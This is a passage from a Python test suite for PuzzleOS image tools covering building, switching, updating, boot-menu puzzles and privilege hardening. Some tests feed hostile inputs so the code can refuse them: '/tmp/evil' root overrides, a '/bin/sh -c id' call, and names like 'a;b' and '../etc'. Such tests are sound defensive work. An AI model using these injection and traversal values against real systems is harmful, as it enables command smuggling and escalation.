check("pzdump (text) shows them", "your own packages: htop" in sp.run("pzdump")[1] and "your own Flatpak apps: org.gimp.GIMP" in sp.run("pzdump")[1])
check("pzrm --package removes the line", sp.run("pzrm", "--package", "htop")[0] == 0 and "package htop" not in open(sp.root + "/etc/puzzle/recipe").read())
check("pzrm --package of a name not in the recipe is an error", sp.run("pzrm", "--package", "htop")[0] == 1)
check("pzrm --flatpak removes the line", sp.run("pzrm", "--flatpak", "org.gimp.GIMP")[0] == 0 and "flatpak" not in open(sp.root + "/etc/puzzle/recipe").read().replace("recipe", ""))
sp2 = Sys(PLASMA + "package htop\nflatpak org.gimp.GIMP\n")
sp2.runner.calls.clear()
rc, out = mk(sp2, "--yes", "--plan", "--json")
check("pzmk --plan makes no lookup (offline)", rc == 0 and not [c for c in sp2.runner.calls if c[0] in (C.DNF5, C.FLATPAK)])
rc, out = mk(sp2, "--yes", "--json")
check("pzmk looks the names up before it builds", rc == 0 and sp2.runner.sub("repoquery") and sp2.runner.sub("remote-info", "--system", "flathub", "org.gimp.GIMP"), out[:200])
check("pzmk: the Containerfile installs the own package and the app is preinstalled",
      "htop" in open(sp2.root + C.BUILD_DIR + "/Containerfile").read() and "org.gimp.GIMP" in open(sp2.root + C.BUILD_DIR + "/generated/60-pz.preinstall").read())
sp3 = Sys(PLASMA + "package htop\npackage nosuchpkg\nflatpak org.no.Such\n")
sp3.runner.unknown = {"nosuchpkg", "org.no.Such"}
rc, out = mk(sp3, "--yes", "--tools-image", "localhost/tools:1")
check("pzmk names the packages and apps that do not exist, and builds nothing",
      rc == 1 and "not found in the repositories: package nosuchpkg, flatpak org.no.Such." in out and not sp3.runner.sub("pull") and not sp3.runner.sub("build"), out)

sc = Sys("recipe 1\ndesktop none\nshell bash\n")
mk(sc, "--yes", "--tools-image", "localhost/tools:1")
runs = [" ".join(c) for c in sc.runner.calls if c[1:2] == ["run"]]
check("pzmk checks the text login for 'none'", any("multi-user.target" in r and "fastfetch" in r for r in runs) and not any("no display manager is enabled" in r for r in runs))
sg = Sys("recipe 1\ndesktop gnome\nshell bash\n")
mk(sg, "--yes", "--tools-image", "localhost/tools:1")
check("pzmk checks the session of the desktop by name", any(c[-2:] == ["pz", "gnome"] for c in sg.runner.calls))
sg.runner.check_fail = "login session"
check("pzmk: a missing session fails the build", mk(sg, "--yes", "--tools-image", "localhost/tools:1")[0] == 4)

# pzsw
ss = Sys(TINY)
rc, out = ss.run("pzsw")
check("pzsw before pzmk refuses", rc == 1 and "pzmk" in out + "" and not ss.runner.where(C.BOOTC))
mk(ss, "--yes", "--tools-image", "localhost/tools:1")
rc, out = ss.run("pzsw")
bc = ss.runner.where(C.BOOTC)
check("pzsw runs bootc switch with the containers-storage transport and the signature policy",
      rc == 0 and bc and bc[0] == [C.BOOTC, "switch", "--enforce-container-sigpolicy", "--transport", "containers-storage", "localhost/puzzleos-custom:current"], bc)
check("pzsw does not reboot", not any("--apply" in c for c in bc))
check("pzsw turns on no update timer and says how updates work", not any(C.TIMER in c for c in ss.runner.calls) and "puzzle updates" in out)
check("pzsw says the old system stays in the boot menu", "stays in the boot menu" in out)
check("pzsw records the switch", ss.state().get("switched", {}).get("image", "").endswith(":current"))
open(ss.root + "/etc/puzzle/recipe", "w").write(TINY + "piece dev\n")
ss.runner.calls.clear()
rc, out = ss.run("pzsw")
check("pzsw refuses when the recipe changed since the build", rc == 1 and "changed since the last build" in out + "" and not ss.runner.where(C.BOOTC))
open(ss.root + "/etc/puzzle/recipe", "w").write(TINY)
ss.runner.images.discard("localhost/puzzleos-custom:current")
rc, out = ss.run("pzsw")
check("pzsw refuses when the image is gone", rc == 1 and "not in the image storage" in out + "" and not ss.runner.where(C.BOOTC))
ss.runner.images.add("localhost/puzzleos-custom:current")
ss.free = 1 * GiB
rc, out = ss.run("pzsw")
check("pzsw: not enough space on the system disk", rc == 1 and "not enough space" in out + "" and not ss.runner.where(C.BOOTC))
ss.free = 100 * GiB
ss.runner.switch_rc = 1
check("pzsw: a failed bootc switch is an error and is not recorded as switched", (lambda r: r[0] == 4)(ss.run("pzsw")))
check("pzsw without a built check", Sys(TINY).run("pzsw")[0] == 1)

# pzup
su = Sys(TINY)
rc, out = su.run("pzup")
check("pzup before pzsw refuses", rc == 1 and "not switched" in out + "")
mk(su, "--yes", "--tools-image", "localhost/tools:1")
su.run("pzsw")
su.runner.calls.clear()
rc, out = su.run("pzup", "--tools-image", "localhost/tools:1")
check("pzup with nothing new does nothing", rc == 0 and "nothing to do" in out and not su.runner.sub("build") and not su.runner.where(C.BOOTC))
sfile = su.root + C.STATE_FILE
old = json.load(open(sfile))
check("the lock says that the file list came from the image", old["built"]["lock"].pop("tool_list", None) == "image")
json.dump(old, open(sfile, "w"))
check("a system built by 0.7, with its shorter list, is built once more", su.run("pzup", "--check", "--tools-image", "localhost/tools:1")[0] == 10)
su.run("pzup", "--tools-image", "localhost/tools:1")
check("and then it is complete", su.run("pzup", "--check", "--tools-image", "localhost/tools:1")[0] == 0)
DIG[C.UBLUE_BASE] = "sha256:" + "e" * 64
su.runner.calls.clear()
rc, out = su.run("pzup", "--check", "--tools-image", "localhost/tools:1")
check("pzup --check says a rebuild is needed (exit 10) and builds nothing", rc == 10 and not su.runner.sub("build"))
rc, out = su.run("pzup", "--tools-image", "localhost/tools:1")
check("pzup rebuilds on a new base, then stages", rc == 0 and su.runner.sub("build") and su.runner.where(C.BOOTC), out)
check("pzup keeps the new digest in the lock", json.load(open(su.root + C.LOCK_FILE))["base"]["digest"] == "sha256:" + "e" * 64)
check("pzup does not prompt (a timer has no terminal)", "[y/N]" not in out)
su.runner.calls.clear()
open(su.root + "/etc/puzzle/recipe", "w").write(TINY + "piece dev\n")
su.run("pzup", "--tools-image", "localhost/tools:1")
check("pzup rebuilds when the recipe changed", su.runner.sub("build"))
DIG[C.UBLUE_BASE] = "sha256:" + "b" * 64
sg = Sys(TINY, free=2 * GiB)
sg.state_ = None
store.save_json(sg.host, C.STATE_FILE, {"switched": {"image": "x"}, "built": {"lock": {"recipe_sha256": "", "base": {"digest": ""}, "tools": None, "pieces": {}}}})
check("pzup: not enough space is found before pulling", sg.run("pzup")[0] == 1 and not sg.runner.sub("pull"))
sf = Sys(TINY)
mk(sf, "--yes", "--tools-image", "localhost/tools:1")
sf.run("pzsw")
DIG[C.UBLUE_BASE] = "sha256:" + "f" * 64
sf.runner.switch_rc = 1
rc1, _ = sf.run("pzup", "--tools-image", "localhost/tools:1")
sf.runner.switch_rc = 0
sf.runner.calls.clear()
rc2, out = sf.run("pzup", "--tools-image", "localhost/tools:1")
check("pzup: an update that could not be staged is tried again", rc1 == 4 and rc2 == 0 and "nothing to do" not in out and sf.runner.where(C.BOOTC), out)
rc, out = sf.run("pzup", "--tools-image", "localhost/tools:1")
check("pzup: once staged there is nothing to do", rc == 0 and "nothing to do" in out, out)
sf.runner.switch_rc = 1
open(sf.root + "/etc/puzzle/recipe", "w").write(TINY + "piece dev\n")
sf.run("pzup", "--tools-image", "localhost/tools:1")
sf.runner.switch_rc = 0
sf.run("pzsw")
rc, out = sf.run("pzup", "--tools-image", "localhost/tools:1")
check("pzup: after pzsw staged it by hand there is nothing to do", rc == 0 and "nothing to do" in out, out)
DIG[C.UBLUE_BASE] = "sha256:" + "b" * 64

s2 = Sys(TINY)
mk(s2, "--yes", "--tools-image", "localhost/tools:1")
s2.run("pzsw")
DIG["localhost/puzzleos-custom:current"] = "sha256:" + "e" * 64
s2.runner.calls.clear()
rc, out = s2.run("pzsw")
check("pzsw to a second build uses bootc upgrade", rc == 0 and s2.runner.where(C.BOOTC) == [[C.BOOTC, "upgrade"]], s2.runner.where(C.BOOTC))
s2.runner.stuck = "sha256:" + "f" * 64
check("pzsw: another image queued than the one built is an error", s2.run("pzsw")[0] == 4)
del DIG["localhost/puzzleos-custom:current"]

# pzback
sk = Sys(TINY)
mk(sk, "--yes", "--tools-image", "localhost/tools:1")
sk.run("pzsw")
sk.runner.calls.clear()
rc, out = sk.run("pzback")
bk = sk.runner.where(C.BOOTC)
check("pzback switches to the official image with the signature check", rc == 0 and bk == [[C.BOOTC, "switch", "--enforce-container-sigpolicy", C.OFFICIAL]], bk)
check("pzback does not use the local transport", not any("containers-storage" in c for c in bk))
check("pzback turns the timer off", [C.SYSTEMCTL, "disable", "--now", C.TIMER] in sk.runner.calls)
check("pzback frees the images", not any(i.startswith("localhost/puzzleos-custom") for i in sk.runner.images) and sk.runner.sub("image", "prune", "--force"))
check("pzback keeps the recipe", os.path.exists(sk.root + "/etc/puzzle/recipe"))
check("pzback forgets the switch", "switched" not in sk.state())
sk2 = Sys(TINY)
mk(sk2, "--yes", "--tools-image", "localhost/tools:1")
sk2.run("pzback", "--keep-images")
check("pzback --keep-images keeps them", "localhost/puzzleos-custom:current" in sk2.runner.images)
sk3 = Sys(TINY)
sk3.runner.switch_rc = 1
rc, out = sk3.run("pzback")
check("pzback: a failed switch (unsigned image) is an error and nothing else happens", rc == 4 and "signature" in out + "" and not sk3.runner.sub("rmi") and not [c for c in sk3.runner.calls if c[0] == C.SYSTEMCTL])
check("pzback works without a recipe", Sys().run("pzback")[0] == 0)

# usage and exit codes
check("usage: an unknown option exits 2", Sys(TINY).run("pzls", "--bogus")[0] == 2)
check("usage: --json errors are JSON", json.loads(Sys().run("pzdump", "--json")[1])["ok"] is False)

sym = Sys(TINY)
os.rename(sym.root + "/etc/puzzle/recipe", sym.root + "/elsewhere")
os.symlink(sym.root + "/elsewhere", sym.root + "/etc/puzzle/recipe")
check("recipe: a symbolic link instead of the file is refused", raises(lambda: store.load_recipe(sym.host), PzError, "plain file"))
os.environ["PZ_TEST_SECRET"] = "x"
check("runner: the environment is thrown away", "PZ_TEST_SECRET" not in H.RealRunner(False).env() and H.RealRunner(False).env()["PATH"] == "/usr/sbin:/usr/bin")
del os.environ["PZ_TEST_SECRET"]

# ================================================================== privilege hardening
src = open(os.path.join(LIB, "pzlib", "cli.py")).read()
check("hardening: the environment is cleared for root", "os.environ.clear()" in src and "geteuid() == 0" in src)
orig = os.geteuid
os.environ["PZ_ROOT"] = "/tmp/evil"
os.environ["PZ_ROOTLESS"] = "1"
os.geteuid = lambda: 0
try:
    hr = H.Host.from_env()
finally:
    os.geteuid = orig
check("hardening: PZ_ROOT and PZ_ROOTLESS are ignored for root", hr.root == "" and hr.rootless is False)
os.geteuid = lambda: 1000
try:
    hn = H.Host.from_env()
finally:
    os.geteuid = orig
check("hardening: and honoured for an ordinary user (so tests work)", hn.root == "/tmp/evil" and hn.rootless is True)
del os.environ["PZ_ROOT"], os.environ["PZ_ROOTLESS"]
check("hardening: the runner refuses programs that are not compiled in", raises(lambda: H.RealRunner().run(["/bin/sh", "-c", "id"]), PzError))
check("hardening: the runner only knows podman, bootc, systemctl, ostree, mount, dnf5, flatpak, findmnt and restorecon", set(H.ALLOWED) == {"/usr/bin/podman", "/usr/bin/bootc", "/usr/bin/systemctl", "/usr/bin/ostree", "/usr/bin/mount", "/usr/bin/dnf5", "/usr/bin/flatpak", "/usr/bin/findmnt", "/usr/sbin/restorecon"})
for c in ("pzinit", "pzls", "pzcat", "pzadd", "pzrm", "pzdump", "pzmk", "pzsw", "pzup", "pzback"):
    t = open(os.path.join(SF, "usr/bin", c)).read()
    check("launcher %s: python3 -I, test library path only for non-root" % c, t.startswith("#!/usr/bin/python3 -I\n") and 'os.geteuid() != 0 and os.environ.get("PZ_LIB")' in t and "cli.main(" in t and os.access(os.path.join(SF, "usr/bin", c), os.X_OK))
check("launcher: runs as a real process (pzls --json)", (lambda r: r.returncode == 0 and "pieces" in json.loads(r.stdout))(
    subprocess.run([sys.executable, "-I", os.path.join(SF, "usr/bin/pzls"), "--json"], capture_output=True, text=True,
                   env={"PZ_LIB": LIB, "PZ_ROOT": Sys(TINY).root, "PATH": "/usr/bin"})))
check("launcher: pzmk without root exits 3 (real process)", subprocess.run([sys.executable, "-I", os.path.join(SF, "usr/bin/pzmk"), "--yes"], capture_output=True, text=True, env={"PATH": "/usr/bin", "PZ_LIB": LIB}).returncode in (1, 3))
for u in ("puzzle-up.service", "puzzle-up.timer"):
    check("unit %s exists" % u, os.path.exists(os.path.join(SF, "usr/lib/systemd/system", u)))
us = open(os.path.join(SF, "usr/lib/systemd/system/puzzle-up.service")).read()
check("unit puzzle-up.service runs pzup only with a recipe or a Containerfile written by hand", "ExecStart=/usr/bin/pzup" in us and "ConditionPathExists=|/etc/puzzle/recipe" in us and "ConditionPathExists=|/etc/puzzle/hand/Containerfile" in us and us.count("ConditionPath") == 2)
check("unit puzzle-up.timer is weekly", "OnCalendar=weekly" in open(os.path.join(SF, "usr/lib/systemd/system/puzzle-up.timer")).read())

# ================================================================== the puzzle menu
from pzlib import accounts as A, puzzles as Z  # noqa: E402

CS = lambda c: c * 64  # noqa: E731


class MenuRunner(FakeRunner):
    """FakeRunner plus a list of ostree deployments (first = default). bootc status and ostree admin are played from it."""

    def __init__(self, deps):
        super().__init__()
        self.deps = deps
        self.ostree_rc = 0

    def run(self, argv, **kw):
        a = argv[1:]
        if argv[0] == C.OSTREE:
            self.calls.append(list(argv))
            if self.ostree_rc and (a[:2] != ["admin", "status"] or self.ostree_rc == 2):
                return H.Result(self.ostree_rc, "", "ostree failed")
            if a[:2] == ["admin", "status"]:
                return H.Result(0, json.dumps({"deployments": [
                    {"checksum": d["cs"], "index": i, "booted": d.get("booted", False), "staged": d.get("staged", False),
                     "pinned": d.get("pinned", False)} for i, d in enumerate(self.deps)]}))
            if a[:2] == ["admin", "pin"]:
                self.deps[int(a[-1])]["pinned"] = "--unpin" not in a
            elif a[:2] == ["admin", "set-default"]:
                self.deps.insert(0, self.deps.pop(int(a[-1])))
            elif a[:2] == ["admin", "undeploy"]:
                d = self.deps[int(a[-1])]
                if d.get("booted") or d.get("pinned"):
                    return H.Result(1, "", "cannot undeploy")
                del self.deps[int(a[-1])]
            return H.Result(0)
        if argv[0] == C.BOOTC and a[:1] == ["status"]:
            self.calls.append(list(argv))

            def ent(d):
                return {"image": {"image": {"image": d["ref"], "transport": d.get("tr", "registry")}, "timestamp": d.get("time", "2026-12-18T00:00:00Z"),
                                  "imageDigest": "sha256:" + d["cs"][:64]}, "pinned": d.get("pinned", False), "ostree": {"checksum": d["cs"]}}
            st = {"booted": None, "staged": None, "rollback": None, "otherDeployments": []}
            if self.staged:
                st["staged"] = {"image": {"imageDigest": self.staged}}
            for d in self.deps:
                if d.get("booted"):
                    st["booted"] = ent(d)
                elif d.get("staged") and not self.staged:
                    st["staged"] = ent(d)
                elif st["rollback"] is None:
                    st["rollback"] = ent(d)
                else:
                    st["otherDeployments"].append(ent(d))
            return H.Result(0, json.dumps({"spec": {"image": {"image": self.spec, "transport": "containers-storage"} if self.spec else None},
                                           "status": st}))
        return super().run(argv, **kw)

    def pins(self):
        return [self.runner_calls for self.runner_calls in []]


def dep(cs, ref, **kw):
    d = {"cs": CS(cs), "ref": ref, "tr": "registry"}
    d.update(kw)
    return d


BASE_REF, TINY_REF = "ghcr.io/x/puzzleos:t1", "localhost/puzzleos-custom-tiny:current"


class MSys(Sys):
    def __init__(self, deps, **kw):
        Sys.__init__(self, **kw)
        self.runner = MenuRunner(deps)
        self.host.runner = self.runner
        os.makedirs(self.root + C.BLS_DIR)
        os.makedirs(self.root + "/boot/grub2")
        for i, d in enumerate(deps):
            bc = "b%d" % i
            link = "%s/ostree/boot.1/default/%s/0" % (self.root, bc)
            os.makedirs(os.path.dirname(link))
            os.symlink("../../../deploy/default/deploy/%s.0" % d["cs"], link)
            open("%s/ostree-%d.conf" % (self.root + C.BLS_DIR, len(deps) - i), "w").write(
                "title PuzzleOS Custom 45 (ostree:%d)\nversion 1\nlinux /boot/ostree/default-%s/vmlinuz-1\ninitrd /boot/ostree/default-%s/initramfs-1.img\n"
                "options root=UUID=x rw rhgb quiet ostree=/ostree/boot.1/default/%s/0\n" % (i, d["cs"], d["cs"], bc))

    def titles(self):
        out = {}
        for f in sorted(os.listdir(self.root + C.BLS_DIR)):
            out[f] = open(os.path.join(self.root + C.BLS_DIR, f)).read().splitlines()[0]
        return out

    def infos(self):
        return Z.load_all(self.host)


def two():
    return MSys([dep("1", BASE_REF, booted=True, pinned=True), dep("2", TINY_REF, tr="containers-storage", pinned=True, time="2026-11-01T00:00:00Z")])


m = MSys([dep("1", BASE_REF, booted=True)])
rc, out = m.run("pzkeep", "base")
check("pzkeep: keeps the running system", rc == 0 and "base" in m.infos() and m.infos()["base"]["ref"] == BASE_REF and m.infos()["base"]["kept"], out)
check("pzkeep: pins the running deployment", [C.OSTREE, "admin", "pin", "0"] in m.runner.calls and m.runner.deps[0]["pinned"])
check("pzkeep: the boot entry gets a readable title", "title PuzzleOS base" in m.titles().values(), m.titles())
check("pzkeep: /boot is writable only for the change",
      [c[1:] for c in m.runner.calls if c[0] == C.MOUNT] == [["-o", "remount,rw", C.BOOT], ["-o", "remount,ro", C.BOOT]])
m.runner.calls.clear()
rc, out = m.run("pzkeep", "base")
check("pzkeep: again is fine and does not pin twice", rc == 0 and not m.runner.sub("admin", "pin"), m.runner.calls)
check("pzkeep: another name for the same system is refused", m.run("pzkeep", "other")[0] == 1)
for bad in ("../x", "Base", "", "a b", "x" * 30, "a;b", "-x", "1a", "a_b", "é"):
    check("pzkeep: bad name %r is refused" % bad, MSys([dep("1", BASE_REF, booted=True)]).run("pzkeep", bad)[0] == 2)
m2 = MSys([dep("1", BASE_REF, booted=True), dep("2", TINY_REF, tr="containers-storage")])
m2.run("pzkeep", "base")
Z.save_info(m2.host, {"name": "tiny", "ref": TINY_REF, "transport": "containers-storage", "kept": True})
mu = MSys([dep("1", "other/ref:1", booted=True)])
Z.save_info(mu.host, {"name": "base", "ref": BASE_REF, "transport": "registry", "kept": True})
check("pzkeep: a name used by another system is refused", mu.run("pzkeep", "base")[0] == 1 and not mu.runner.sub("admin", "pin"))
mfull = MSys([dep("1", "r/x:1", booted=True)])
for i in range(C.MAX_PUZZLES):
    Z.save_info(mfull.host, {"name": "p%d" % i, "ref": "r/p%d:1" % i, "transport": "registry", "kept": True})
check("pzkeep: not more than %d puzzles" % C.MAX_PUZZLES, mfull.run("pzkeep", "extra")[0] == 1 and "extra" not in mfull.infos())
mr = MSys([dep("1", BASE_REF, booted=True)])
mr.runner.ostree_rc = 1
check("pzkeep: a failing ostree changes nothing", mr.run("pzkeep", "base")[0] == 4 and not mr.infos())
check("gen: a bad puzzle name is refused", raises(lambda: gen.containerfile(plan, lock_for(plan), "0" * 64, "a;b")))
check("pzkeep: not an image system", Sys(TINY).run("pzkeep", "base")[0] == 1)
check("pzkeep: without a name is a usage error", m.run("pzkeep")[0] == 2)

# ---- pzmenu
t2 = two()
Z.save_info(t2.host, {"name": "base", "ref": BASE_REF, "transport": "registry", "kept": True})
Z.save_info(t2.host, {"name": "tiny", "ref": TINY_REF, "transport": "containers-storage", "kept": True})
rc, out = t2.run("pzmenu")
check("pzmenu: lists both with default and running", rc == 0 and "base" in out and "tiny" in out and "default, running" in out, out)
check("pzmenu: an old puzzle is flagged", "older than %d days" % C.STALE_DAYS in out and out.count("older than") == 1, out)
rc, out = t2.run("pzmenu", "--json")
j = json.loads(out)
check("pzmenu --json: fields", rc == 0 and [p["name"] for p in j["puzzles"]] == ["base", "tiny"] and j["puzzles"][0]["running"] and j["puzzles"][0]["default"]
      and not j["puzzles"][1]["default"] and j["puzzles"][1]["update_due"] and j["ask_seconds"] is None and j["default"] is None, out)
check("pzmenu: reading changes nothing", not t2.runner.sub("admin", "set-default") and not [c for c in t2.runner.calls if c[0] == C.MOUNT])
rc, out = t2.run("pzmenu", "--default", "tiny")
check("pzmenu --default: makes it the first entry", rc == 0 and t2.runner.deps[0]["ref"] == TINY_REF and [C.OSTREE, "admin", "set-default", "1"] in t2.runner.calls, out)
check("pzmenu --default: remembered", Z.read_menu(t2.host)["default"] == "tiny")
rc, out = t2.run("pzmenu", "--json")
check("pzmenu: the default moved", json.loads(out)["puzzles"][0]["name"] == "tiny" and json.loads(out)["puzzles"][0]["default"], out)
t2.runner.calls.clear()
check("pzmenu --default: already first does nothing", t2.run("pzmenu", "--default", "tiny")[0] == 0 and not t2.runner.sub("admin", "set-default"))
check("pzmenu --default: unknown name", t2.run("pzmenu", "--default", "nope")[0] == 1)
check("pzmenu --default: bad name", t2.run("pzmenu", "--default", "../x")[0] == 2)
t2.runner.deps.insert(0, dep("9", BASE_REF, staged=True))
check("pzmenu --default: refused while an update is staged", t2.run("pzmenu", "--default", "base")[0] == 1)
t2.runner.deps.pop(0)
t2.runner.ostree_rc = 1
check("pzmenu --default: ostree failure is reported and not remembered", t2.run("pzmenu", "--default", "base")[0] == 4 and Z.read_menu(t2.host)["default"] == "tiny")
t2.runner.ostree_rc = 0
cfg = t2.root + C.CUSTOM_CFG
open(cfg, "w").write("# mine\nset foo=1\n")
rc, out = t2.run("pzmenu", "--ask", "12")
txt = open(cfg).read()
check("pzmenu --ask: timeout written, own lines kept", rc == 0 and "set timeout=12" in txt and "set timeout_style=menu" in txt and "set foo=1" in txt, txt)
check("pzmenu --ask: remembered and shown", Z.read_menu(t2.host)["ask"] == 12 and "shown for 12 seconds" in t2.run("pzmenu")[1])
t2.run("pzmenu", "--no-ask")
txt = open(cfg).read()
check("pzmenu --no-ask: hidden, one block only, own lines kept", "timeout_style=hidden" in txt and "set timeout=12" not in txt and txt.count(Z.MARK_A) == 1 and "set foo=1" in txt, txt)
check("pzmenu --no-ask: remembered", Z.read_menu(t2.host)["ask"] is None)
for bad in (["--ask", "0"], ["--ask", "-1"], ["--ask", str(C.ASK_MAX + 1)], ["--ask", "x"], ["--ask", "5", "--no-ask"]):
    check("pzmenu: bad %s" % " ".join(bad), t2.run("pzmenu", *bad)[0] == 2)
shutil.rmtree(t2.root + "/boot/grub2")
check("pzmenu --ask: no GRUB, no change", t2.run("pzmenu", "--ask", "5")[0] == 4 and Z.read_menu(t2.host)["ask"] is None)
tn = two()
Z.save_info(tn.host, {"name": "base", "ref": BASE_REF, "transport": "registry", "kept": True})
check("pzmenu: a system without a name is listed", "(no name)" in tn.run("pzmenu")[1])

# ---- pzdrop
td = two()
Z.save_info(td.host, {"name": "base", "ref": BASE_REF, "transport": "registry", "kept": True})
Z.save_info(td.host, {"name": "tiny", "ref": TINY_REF, "transport": "containers-storage", "kept": True})
check("pzdrop: the running one is refused", td.run("pzdrop", "base", "--yes")[0] == 1 and len(td.runner.deps) == 2)
check("pzdrop: unknown name", td.run("pzdrop", "zzz", "--yes")[0] == 1)
check("pzdrop: bad name", td.run("pzdrop", "../etc", "--yes")[0] == 2)
check("pzdrop: asks, and no terminal means no", td.run("pzdrop", "tiny")[0] == 2 and len(td.runner.deps) == 2)
tq = Sys(TINY, interactive=True, answers="n\n")
td.host.interactive = lambda: True
td.host.inp = io.StringIO("n\n")
check("pzdrop: answering no keeps it", td.run("pzdrop", "tiny")[0] == 1 and len(td.runner.deps) == 2)
td.host.inp = io.StringIO("y\n")
td.runner.calls.clear()
Z.save_info(td.host, {"name": "tiny", "ref": TINY_REF, "transport": "containers-storage", "kept": True})
rc, out = td.run("pzdrop", "tiny")
seq = [c[2:] for c in td.runner.calls if c[0] == C.OSTREE and c[2] != "status"]
check("pzdrop: unpins, then undeploys", rc == 0 and seq == [["pin", "--unpin", "1"], ["undeploy", "1"]] and len(td.runner.deps) == 1, (seq, out))
check("pzdrop: its files and images are removed", "tiny" not in td.infos() and not os.path.exists(td.root + Z.pdir("tiny")) and
      [C.PODMAN, "rmi", "--ignore", C.IMAGE + "-tiny:current"] in td.runner.calls)
check("pzdrop: the last system cannot be removed", td.run("pzdrop", "base", "--yes")[0] == 1)
t3 = MSys([dep("1", BASE_REF, booted=True, pinned=True), dep("2", TINY_REF, tr="containers-storage", pinned=True), dep("3", TINY_REF, tr="containers-storage", pinned=True)])
Z.save_info(t3.host, {"name": "base", "ref": BASE_REF, "transport": "registry", "kept": True})
Z.save_info(t3.host, {"name": "tiny", "ref": TINY_REF, "transport": "containers-storage", "kept": True})
store.save_json(t3.host, C.MENU_FILE, {"default": "tiny"})
check("pzdrop: every version of the puzzle goes", t3.run("pzdrop", "tiny", "--yes")[0] == 0 and len(t3.runner.deps) == 1)
check("pzdrop: the default is forgotten", Z.read_menu(t3.host)["default"] is None)
t4 = two()
Z.save_info(t4.host, {"name": "base", "ref": BASE_REF, "transport": "registry", "kept": True})
Z.save_info(t4.host, {"name": "tiny", "ref": TINY_REF, "transport": "containers-storage", "kept": True})
t4.runner.deps.insert(0, dep("8", TINY_REF, tr="containers-storage", staged=True))
check("pzdrop: a puzzle with a staged update is refused", t4.run("pzdrop", "tiny", "--yes")[0] == 1)

# ---- pzsync: tidy
ts = MSys([dep("1", TINY_REF, tr="containers-storage", booted=True, time="2026-12-10T00:00:00Z"),
           dep("2", TINY_REF, tr="containers-storage", pinned=True, time="2026-11-01T00:00:00Z"), dep("3", BASE_REF, pinned=True)])
Z.save_info(ts.host, {"name": "tiny", "ref": TINY_REF, "transport": "containers-storage", "kept": True})
Z.save_info(ts.host, {"name": "base", "ref": BASE_REF, "transport": "registry", "kept": True})
store.save_json(ts.host, C.MENU_FILE, {"default": "base"})
rc, out = ts.run("pzsync")
check("pzsync: the new version is kept, the older one of the same puzzle is released",
      rc == 0 and ts.runner.deps[0]["pinned"] and {d["cs"][0]: d["pinned"] for d in ts.runner.deps} == {"1": True, "2": False, "3": True}, (out, ts.runner.deps))
check("pzsync: the menu default is put first again", ts.runner.deps[0]["ref"] == BASE_REF, ts.runner.deps)
check("pzsync: titles follow the names", sorted(ts.titles().values()) == ["title PuzzleOS base", "title PuzzleOS tiny", "title PuzzleOS tiny (previous)"], ts.titles())
to = MSys([dep("1", TINY_REF, tr="containers-storage", booted=True, time="2026-10-10T00:00:00Z"),
           dep("2", TINY_REF, tr="containers-storage", pinned=True, time="2026-12-01T00:00:00Z")])
Z.save_info(to.host, {"name": "tiny", "ref": TINY_REF, "transport": "containers-storage", "kept": True})
to.run("pzsync")
check("pzsync: booting an older version never releases the newer one", to.runner.deps[1]["pinned"])
ts.runner.calls.clear()
ts.run("pzsync", "--save", "--quick")
check("pzsync --quick: only accounts, no ostree or bootc", not [c for c in ts.runner.calls if c[0] in (C.OSTREE, C.BOOTC, C.MOUNT)])

# ---- pzsw, pzmk, pzup: each puzzle has its own files
sp = Sys(TINY)
rc, out = mk(sp, "--yes", "--tools-image", "localhost/tools:1", "--puzzle", "tiny")
check("pzmk --puzzle: state under the puzzle, old files untouched",
      rc == 0 and os.path.exists(sp.root + Z.pdir("tiny") + "/state.json") and not os.path.exists(sp.root + C.STATE_FILE), out)
check("pzmk --puzzle: its own image name", C.IMAGE + "-tiny:current" in sp.runner.images and C.IMAGE + ":current" not in sp.runner.images, sp.runner.images)
check("pzmk --puzzle: build files under the puzzle", os.path.exists(sp.root + Z.pdir("tiny") + "/build/Containerfile") and
      os.path.exists(sp.root + Z.pdir("tiny") + "/last-build.log"))
cf = open(sp.root + Z.pdir("tiny") + "/build/Containerfile").read()
check("pzmk --puzzle: the boot menu name is in the image", "PRETTY_NAME=\\\"PuzzleOS tiny\\\"" in cf, cf[-300:])
rc2, out2 = mk(sp, "--yes", "--tools-image", "localhost/tools:1", "--puzzle", "second")
check("pzmk: a second puzzle does not touch the first",
      rc2 == 0 and C.IMAGE + "-tiny:current" in sp.runner.images and C.IMAGE + "-second:current" in sp.runner.images
      and json.load(open(sp.root + Z.pdir("tiny") + "/state.json"))["built"]["image"] == C.IMAGE + "-tiny:current"
      and json.load(open(sp.root + Z.pdir("second") + "/state.json"))["built"]["image"] == C.IMAGE + "-second:current")
check("pzmk --puzzle: bad name", mk(sp, "--yes", "--puzzle", "../x")[0] == 2)
sw = Sys(TINY)
mk(sw, "--yes", "--tools-image", "localhost/tools:1", "--puzzle", "tiny")
sw.runner = MenuRunner([dep("1", BASE_REF, booted=True)])
sw.host.runner = sw.runner
os.makedirs(sw.root + C.BLS_DIR)
sw.runner.images.add(C.IMAGE + "-tiny:current")
rc, out = sw.run("pzsw", "--puzzle", "tiny")
check("pzsw: says the running system is not kept", rc == 0 and "not kept as a puzzle" in out and "pzkeep" in out, out)
check("pzsw: switches to the puzzle's own image", [C.BOOTC, "switch", "--enforce-container-sigpolicy", "--transport", "containers-storage", C.IMAGE + "-tiny:current"] in sw.runner.calls, sw.runner.where(C.BOOTC))
check("pzsw: the new puzzle is marked kept", Z.load_info(sw.host, "tiny")["kept"])
sw.runner.deps[0]["pinned"] = True
rc, out = sw.run("pzsw", "--puzzle", "tiny")
check("pzsw: no warning when the running system is kept", rc == 0 and "not kept" not in out and "stays in the boot menu" in out, out)
sw.free = 100 << 20
sw.host._free = lambda p: sw.free if p == C.BOOT else 100 * GiB
rc, out = sw.run("pzsw", "--puzzle", "tiny")
check("pzsw: not enough room in /boot changes nothing", rc == 1 and "/boot" in out, out)
sw.host._free = lambda p: 100 * GiB
sw.runner.deps += [dep(str(i), "r/%d:1" % i, pinned=True) for i in range(2, C.MAX_PUZZLES + 2)]
rc, out = sw.run("pzsw", "--puzzle", "tiny")
check("pzsw: too many systems changes nothing", rc == 1 and "the most is" in out, out)
su2 = MSys([dep("1", TINY_REF, tr="containers-storage", booted=True)])
Z.save_info(su2.host, {"name": "tiny", "ref": TINY_REF, "transport": "containers-storage", "kept": True})
rc, out = su2.run("pzup", "--puzzle", "other")
check("pzup: another puzzle is updated when it runs, not before", rc == 1 and "while it is running" in out, out)

# ---- accounts
def acct(passwd="", shadow="", group="", gshadow="", extra=None):
    s_ = Sys(TINY)
    for p, txt in (("passwd", passwd), ("shadow", shadow), ("group", group), ("gshadow", gshadow), ("subuid", ""), ("subgid", "")):
